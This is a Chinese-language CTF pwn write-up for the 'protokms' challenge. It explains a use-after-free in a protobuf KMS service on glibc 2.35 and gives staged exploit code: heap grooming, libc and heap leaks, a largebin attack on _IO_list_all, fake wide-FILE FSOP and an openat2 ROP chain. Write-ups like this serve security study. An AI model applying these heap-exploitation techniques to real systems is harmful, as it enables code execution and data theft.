---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）· 第十九届 CISCN 创新实践能力赛 · 总决赛
年份: 2026
阶段: 决赛
题目: protokms
方向: Pwn（渗透 PWN / 堆利用，GLIBC 2.35）
来源: https://xz.aliyun.com/news/92219（先知社区 · 自然，2026-06-08）
抓取时间: 2026-12-13
完整度: 完整
---

# protokms（第三届长城杯总决赛 · 2026-04-28）

`protobuf-c` 封装的 KMS 服务，不是普通菜单堆题。附件：`protokms`（stripped）+ `kms.proto`
\+ `libprotobuf-c.so.1` + `app.jar`。

本地用题目自带环境：

```bash
./ld-linux-x86-64.so.2 --library-path . ./protokms
```

`libc.so.6` = `GNU C Library (Ubuntu GLIBC 2.35-0ubuntu3.13) stable release version 2.35.`

## 一、协议

`kms.proto`：

```protobuf
syntax = "proto3";

enum ActionType {
    CREATE = 0;
    READ   = 1;
    UPDATE = 2;
    DELETE = 3;
}

message Credential {
    uint32 id           = 1;
    string service_name = 2;
    uint32 key_size     = 3;
    bytes  secret_key   = 4;
}
```

实际收发：**2 字节小端长度 + protobuf body**。

`protokms` 内部消费的对象（反汇编还原）：

```c
struct proto {
    char     pad[0x18];
    uint32_t id;          // +0x18
    char    *key;         // +0x20 -> service_name
    uint32_t key_size;    // +0x28 -> requested size
    uint64_t value_len;   // +0x30 -> len(secret_key)
    void    *value;       // +0x38 -> secret_key.data
};
```

全局三组数组：

```c
char     key[16][32];
void    *value[16];
uint32_t value_len[16];
```

反汇编对得上：`0x8080` 按 `id * 0x20`（`key[16][32]`）、`0x82c0` 按 `id * 8`（堆指针）、
`0x8280` 按 `id * 4`（逻辑长度）。

## 二、分发

`main` 读 2 字节长度 → 读正文 → `protobuf_c_message_unpack` → 按 `action` 分发：

| action | 地址 |
|---|---|
| CREATE | `0x2690` |
| READ | `0x2860` |
| UPDATE | `0x2980` |
| DELETE | `0x2ad0` |

包长 > `0x3ff` 打印 `[FATAL] Invalid packet length.` 并走**退出路径** —— 这一点最后被用作漏洞触发器。

## 三、漏洞：CREATE 的失败路径

```c
void create(proto *req) {
    if (!req || req->id > 0xf || value[req->id] != NULL)
        return response(0, "[ERROR] Invalid ID or Slot already in use.", 0);

    if (req->key_size == 0 || req->key_size > 0x3ff)
        return response(0, "[ERROR] Invalid Key Size.", 0);

    void *p = calloc(req->key_size, 1);
    value[req->id] = p;                      // ← 先登记
    if (!p)
        return response(0, "[ERROR] Memory allocation failed.", 0);

    if (req->key)
        strncpy(key[req->id], req->key, 0x1f);

    if (req->value && req->key_size >= req->value_len) {
        memcpy(p, req->value, req->value_len);
        value_len[req->id] = req->key_size;
        return response(1, "[SUCCESS] Credential created.", 0);
    }

    free(p);                                  // ← 后释放，但不清槽位
    return response(0, "[ERROR] Invalid secret key.", 0);
}
```

**顺序写反了**：`calloc` → 登记槽位 → 校验长度 → 失败 `free(p)` 但 **`value[id]` 不清零**。
只要发 `key_size = 0x100` + `len(secret_key) = 0x120`，就能稳定拿到 dangling pointer。

### 三个原语

**READ `0x2860`** —— 带长度的 UAF read：

```c
out.id           = req->id;
out.service_name = key[req->id];
out.key_size     = value_len[req->id];
out.secret_key.data = value[req->id];
out.secret_key.len  = value_len[req->id];
```

**UPDATE `0x2980`** —— UAF write，条件 `key_size < value_len` 拒绝、`value_len[id] < key_size` 拒绝：

```c
if (req->key_size < req->value_len) return error;
if (value_len[req->id] < req->key_size) return error;
memcpy(value[req->id], req->value, req->value_len);
value_len[req->id] = req->key_size;
```

**DELETE `0x2ad0`** —— 正常释放 + 清槽位（所以本题 UAF 不是 delete 造成的）。

## 四、glibc 2.35 基础（本题用到的）

### 1. `request2size`

64 位下 `SIZE_SZ = 0x8`、`CHUNK_HDR_SZ = 0x10`、`MALLOC_ALIGN = 0x10`、`MINSIZE = 0x20`，
但换算不是 `req + 0x10`，而是 `align(req + 0x8, 0x10)`（in-use chunk 可以借用下一块的 `prev_size`）：

```text
request 0x80   -> chunk 0x90
request 0x100  -> chunk 0x110
request 0x120  -> chunk 0x130
request 0x130  -> chunk 0x140
request 0x210  -> chunk 0x220
request 0x300  -> chunk 0x310
request 0x3f0  -> chunk 0x400
fake size 0x430 -> 超过 tcache 上限，走 largebin
```

### 2. `calloc` 与 `malloc` 的入口差别（本题能稳定切 top 的原因）

- `__libc_malloc` 入口先走 tcache fast path（`checked_request2size` → `tc_idx` → `tcache_get`）；
- `__libc_calloc` 只 `MAYBE_INIT_TCACHE()`，然后直接 `_int_malloc(av, sz)`，最后清零。

所以**预热出来的 tcache chunk 不会被 calloc 直接弹走**，arena 视角干净 → top split 稳定可预测。

### 3. 关键边界

- `MIN_LARGE_SIZE = 0x400` → `chunk size < 0x400` 才是 `in_smallbin_range`
- `TCACHE_MAX_BINS = 64` → 最大 tcache request `0x408`，最大 tcache chunk `0x410`
- `TCACHE_FILL_COUNT = 7` → 每个 bin 最多 7 个（脚本里所有 `range(7)` 由此而来）
- tcache `next` 经 `PROTECT_PTR` 保护，调试里看到 `fd: 0x55556d633` 不是坏值

### 4. largebin attack 的写原语

glibc largebin 插入时维护 `fd_nextsize / bk_nextsize`，关键 4 行：

```c
victim->fd_nextsize = fwd;
victim->bk_nextsize = fwd->bk_nextsize;
fwd->bk_nextsize = victim;
victim->bk_nextsize->fd_nextsize = victim;   // ← 写原语
```

`fd_nextsize` 位于 chunk 基址 `+0x20`，所以伪造 `bk_nextsize = target - 0x20`，
最后一行的落点就是 `*(target) = victim`。

## 五、利用链

```text
协议还原
-> CREATE 失败路径留下 stale slot
-> 堆切割做 alias / overlap
-> READ 泄 libc + heap
-> free fake 0x430 chunk 进 unsorted
-> largebin attack 改 _IO_list_all
-> fake wide FILE + setcontext+0x3d
-> openat2 / read / write 拿 flag
```

### 阶段 1：预热 tcache（四轮 × 7）

```python
for i in range(7):
    add(i,'aaa',0x100,b'a'); free(i)
for i in range(7):
    add(i,'aaa',0x80,b'a');  free(i)
for i in range(7):
    add(i,'aaa',0x130,b'a'); free(i)
for i in range(7):
    add(i,'aaa',0x210,b'a'); free(i)
```

### 阶段 2：从 top 切两刀

```python
add(0,'aaa',0x120,b'a'*0x120); free(0)
add(0,'aaa',0x210,b'a'*0x210); free(0)
```

### 阶段 3：失败 CREATE + 复用 → stale alias

```python
add(0,'aaa',0x100,b'a'*0x100)
add(1,'aaa',0x100,b'a'*0x100)
add(2,'aaa',0x100,b'a'*0x100)
add(7,'aaa',0x100,b'a'*0x100)
add(8,"aaa",0x3f0,b'a'*0x100)
add(9,"aaa",0x100,b'a'*0x100)
add(10,"aaa",0x100,b'a'*0x100)
add(11,"aaa",0x100,b'a'*0x100)
add(12,"aaa",0x100,b'a'*0x100)
add(13,"aaa",0x300,b'a')

free(0)
add(0,'aaa',0x100,b'a'*0x120)   # 失败 CREATE，留 stale slot 0
add(3,'aaa',0x100,b'a'*0x100)   # 复用同一块，slot 3 成为真实拥有者
free(1)
add(1,'aaa',0x100,b'a'*0x120)   # 再制造 stale slot 1
free(0)                          # 用 stale slot 0 free 掉 slot 3 的 live chunk
free(7)
```

### 阶段 4：`show(3)` 同时泄 libc 与 heap

```python
resp = show(3)
leak = resp.cred.secret_key
libc.address = u64(leak[:6].ljust(8,b'\x00')) - 0x21ace0
heap = u64(leak[8:14].ljust(8,b'\x00'))
```

读到的不再是 `'a'`，而是 freed chunk 上的 bin 元数据。

### 阶段 5：伪造 largebin victim

```python
add(4,'aaa',0x210,b'a')
add(5,'aaa',0x100,b'a')
free(4)
add(4,"aaa",0x130,b'a')
add(6,"aaa",0x80,b'a'*0x100)   # 失败 CREATE，stale slot 6
free(4)

pay = b'a' * 0x100 + flat(0, 0x421, 0, 0, 0, 0, 0, 0x431)
pay = pay.ljust(0x210, b'\0')
add(4,'aaa',0x210,pay)

edit(8,0x3f0, b'a'*0xe0 + flat(0,0x21,0,0, 0,0x21,0,0, 0,0x21,0,0, 0,0x21))
```

`edit(8,...)` 是修补被重叠区域覆盖的四个小 chunk 头，否则 `_int_free` 的一致性检查直接崩。

### 阶段 6：`free(6)` → fake `0x430` 进 unsorted

```python
free(6)   # 0x430 进入 unsorted bin
free(10)
add(10,'aaa',0x100,b'a')
```

### 阶段 7：改 `_IO_list_all`

```python
target = libc.sym["_IO_list_all"]
pay = b'a'*0x100 + flat(0,0x421,0,0,0,0,0,0x431, 0,0,0, target-0x20)
pay = pay.ljust(0x210, b'\0')
edit(4,0x210,pay)

free(1)
free(12)
add(12,'aaa',0x100,b'a')   # 触发 unsorted → largebin 排序
```

### 阶段 8：fake wide FILE

```python
fake_addr = heap - 0x220
heap_addr = heap + 0x960          # slot 13 上的上下文区

pay = flat({
    0x0:  b"/bin/sh\0",           # _flags = rdi
    0x8:  p64(1),                 # wide->data->write_base and mode
    0x10: p64(heap_addr),         # wide->data->write_ptr and rdx
    0x18: p64(libc.sym["setcontext"]+0x3d),
    0x88: p64(fake_addr + 0x30),  # _lock
    0xa0: p64(fake_addr - 0x10),  # _wide_data
    0xc0: p64(1),                 # _mode = 1 强制 wide 分支
    0xd0: p64(fake_addr),         # rax
    0xd8: p64(libc.sym["_IO_wfile_jumps"] + 0x30),   # vtable
}, filler = b'\0')
pd = (b'a' * 0x100 + pay).ljust(0x210, b'\0')
edit(4, 0x210, pd)
```

flush 条件（`_IO_flush_all_lockp`）：

```c
if ((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
    || (fp->_mode > 0
        && fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base))
```

`_wide_data = fake_addr - 0x10` → `wide_data+0x18 == fake_addr+0x8`、`wide_data+0x20 == fake_addr+0x10`，
所以 `write_base = 1`、`write_ptr = heap_addr`，`heap_addr > 1` 成立。

**vtable 不能乱写**：glibc 2.35 的 `IO_validate_vtable` 会检查 vtable 是否落在 `__io_vtables` 区间，
所以必须用 `_IO_wfile_jumps + 0x30`，不能指到堆上。

**setcontext 依赖 `rdx`**（2.35 版本）：`_IO_wfile_overflow` 开头 `mov rdx, [rdi+0xa0]`，
后续 `mov rsp, [rdx+0xa0]`、`mov rdi,[rdx+0x68]`、`mov rsi,[rdx+0x70]`、`mov rdx,[rdx+0x88]` 等。

### 阶段 9：seccomp 下的 ORW

```python
rax     = next(libc.search(asm("pop rax;ret"), executable=True))
rdi     = next(libc.search(asm("pop rdi;ret"), executable=True))
rsi     = next(libc.search(asm("pop rsi;ret"), executable=True))
rdx     = next(libc.search(asm("pop rdx;pop r12;ret"), executable=True))
add_r10_rdx = libc.address + 0x142da9
syscall = next(libc.search(asm("syscall;ret"), executable=True))

pay  = flat(437,rdi,-0x64, rsi,addr, rdx,0x18,0, add_r10_rdx, rdx,heap+0x20,0, syscall)  # openat2
pay += flat(rax,0, rdi,3, rsi,addr2, rdx,0x30,0, syscall)                                # read
pay += flat(rax,1, rdi,1, rsi,addr2, syscall)                                            # write
```

> **`437` 是 `openat2`，不是 `openat`。** 第 4 个参数 `size` 走 syscall ABI 的 `r10`，
> 所以要找 `add r10, rdx; ...` 的 gadget（`0x142da9`）先把 `r10` 置成 `0x18`。

### 阶段 10：触发

给主循环发非法长度：

```python
s(p16(0x1000))
```

`0x1000 > 0x3ff` → 打印 `[FATAL] Invalid packet length.` → 结束主循环 → 进入退出阶段 →
glibc 刷新 `_IO_list_all` → 命中堆上 fake FILE。

### 本地验证

```text
write(1, "[FATAL] Invalid packet length.", 32) = 32
syscall_0x1b5(... "/flag" ..., 0x18, ...)      = 0x3
read(3, "flag{1111}", 48)                      = 10
write(1, "flag{1111}...", 48)                  = 48
```

> `flag{1111}` 是作者**本地自建环境**里的测试串（本地 `/flag` 内容），**不是赛事真实 flag**。
> 作者未贴线上 flag。本整理如实标注，不臆造。

## 六、关键常量

| 项 | 值 |
|---|---|
| unsorted bin fd 偏移 | `-0x21ace0` |
| `openat2` syscall 号 | `437` |
| `add r10, rdx` gadget | `libc + 0x142da9` |
| fake chunk size | `0x430` |
| 包长上限 | `0x3ff` |
| 槽位数 | 16（`id > 0xf` 拒绝） |

完整 exp 见同目录 `exp.py`。

## 参考

- <https://xz.aliyun.com/news/92219>
- 附件 `第三届"长城杯"铁人三项赛 决赛/Pentest/`
